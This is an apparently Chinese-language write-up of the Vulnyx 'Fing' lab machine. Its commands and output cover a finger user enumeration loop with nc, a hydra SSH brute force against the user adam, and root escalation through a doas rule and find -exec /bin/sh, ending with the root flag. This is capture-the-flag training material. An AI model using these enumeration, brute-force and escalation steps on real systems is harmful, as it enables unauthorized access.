---
date: 2024-11-01T12:35:47+08:00
title : 'Vulnyx-Fing'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
# Nmap 7.94SVN scan initiated Thu Oct 31 23:57:26 2024 as: /usr/lib/nmap/nmap --privileged -sT -sV -O -sC -p 22,79,80 -o nmap_tcp_details.txt 192.168.31.185
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
79/tcp open  finger  Linux fingerd
|_finger: No one logged on.\x0D
80/tcp open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.56 (Debian)
MAC Address: 08:00:27:31:1D:1B (Oracle VirtualBox virtual NIC)
```

Finger既是协议名也是应用程序名，最早产生于UNIX，通过它可以查询互联网上主机或用户的状态。Finger通常被用来查询用户是否登录以及用户登录的用户名、登录时间、办公地址、电话、邮件地址等。

```text
$ head -n 10000 /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt > user.dir

$ cat pwn.sh
#!/bin/bash
for i in $(cat ./user.dir);
do echo $i |nc 192.168.31.185 79 | tee -a tmp;
done

Login: adam                             Name: adam
Directory: /home/adam                   Shell: /bin/bash
Last login Sun Apr 23 13:21 2023 (CEST) on pts/0 from 192.168.1.10
No mail.
No Plan.
```

hydra 一下

```text
$ hydra -l adam -P /usr/share/wordlists/rockyou.txt ssh://192.168.31.185 -V
[22][ssh] host: 192.168.31.185   login: adam   password: passion

./linpeas.sh
╔══════════╣ Checking doas.conf
permit nopass keepenv adam as root cmd /usr/bin/find

adam@MiWiFi-RD04-srv:~$ doas -u root /usr/bin/find . -exec /bin/sh \; -quit

# bash
root@MiWiFi-RD04-srv:~# id
uid=0(root) gid=0(root) grupos=0(root)
root@MiWiFi-RD04-srv:~# cat root.txt
1edf2dfe68c6745e93affa42be9a80ce
```
